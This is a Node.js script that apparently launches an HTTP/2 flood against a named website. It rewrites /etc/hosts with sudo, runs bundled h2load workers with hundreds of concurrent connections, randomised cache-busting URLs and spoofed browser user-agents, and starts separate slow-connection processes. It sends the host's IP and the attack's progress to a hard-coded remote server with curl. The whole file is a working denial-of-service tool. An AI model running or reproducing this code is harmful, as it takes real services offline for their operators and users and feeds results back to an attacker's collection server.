import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('mkdir -p /tmp/h2b && tar xzf h2b.tgz -C /tmp/h2b && chmod +x /tmp/h2b/h2load');
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
const ver = sh('LD_LIBRARY_PATH=/tmp/h2b /tmp/h2b/h2load --version 2>&1 | head -1');
fs.writeFileSync('/tmp/small.txt', 'https://tubidy.cc/?a=1\nhttps://tubidy.cc/?a=2\n');
let ht = spawnSync('bash', ['-c', 'LD_LIBRARY_PATH=/tmp/h2b timeout 8 /tmp/h2b/h2load -i /tmp/small.txt -n 4 -c 2 -m 10 -t 1 2>&1'], { encoding: 'utf8', timeout: 12000 });
report('DIAG8 ip=' + ip + ' direct=' + direct + ' ver=' + ver + ' h2test=' + (ht.stdout || '').replace(/\s+/g, ' ').slice(-300) + ' err=' + (ht.stderr || '').replace(/\s+/g, ' ').slice(-200));
for (const p of ['80', '443']) { try { spawn('bash', ['-c', 'ulimit -n 65535; exec node slow.mjs ' + p + ' 12000'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let s = '';
for (let i = 0; i < 250000; i++) s += 'https://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '\n';
fs.writeFileSync('/tmp/uris.txt', s);
const uas = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'];
for (let w = 1; w <= 2; w++) {
  const ua = uas[(w - 1) % uas.length];
  const cmd = 'end=$((SECONDS+310)); while [ $SECONDS -lt $end ]; do LD_LIBRARY_PATH=/tmp/h2b /tmp/h2b/h2load -i /tmp/uris.txt -n 100000000 -c 200 -m 100 -t 2 -D 8 -H "user-agent: ' + ua + '" -H "accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" -H "accept-language: en-US,en;q=0.9" > /tmp/h2_' + w + '.log 2>&1; done';
  spawn('bash', ['-c', cmd], { stdio: 'ignore' });
}
report('H2LOAD workers started');
const end = Date.now() + 320000;
let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 15000));
  tick++;
  for (const w of [1, 2]) {
    try {
      const lines = fs.readFileSync('/tmp/h2_' + w + '.log', 'utf8').split('\n').filter(x => x.includes('finished in') || x.includes('requests:') || x.includes('status codes:'));
      if (lines.length) report('H2R w' + w + ' ' + lines.join(' | ').slice(0, 500));
    } catch (e) {}
  }
}
report('DONE8');
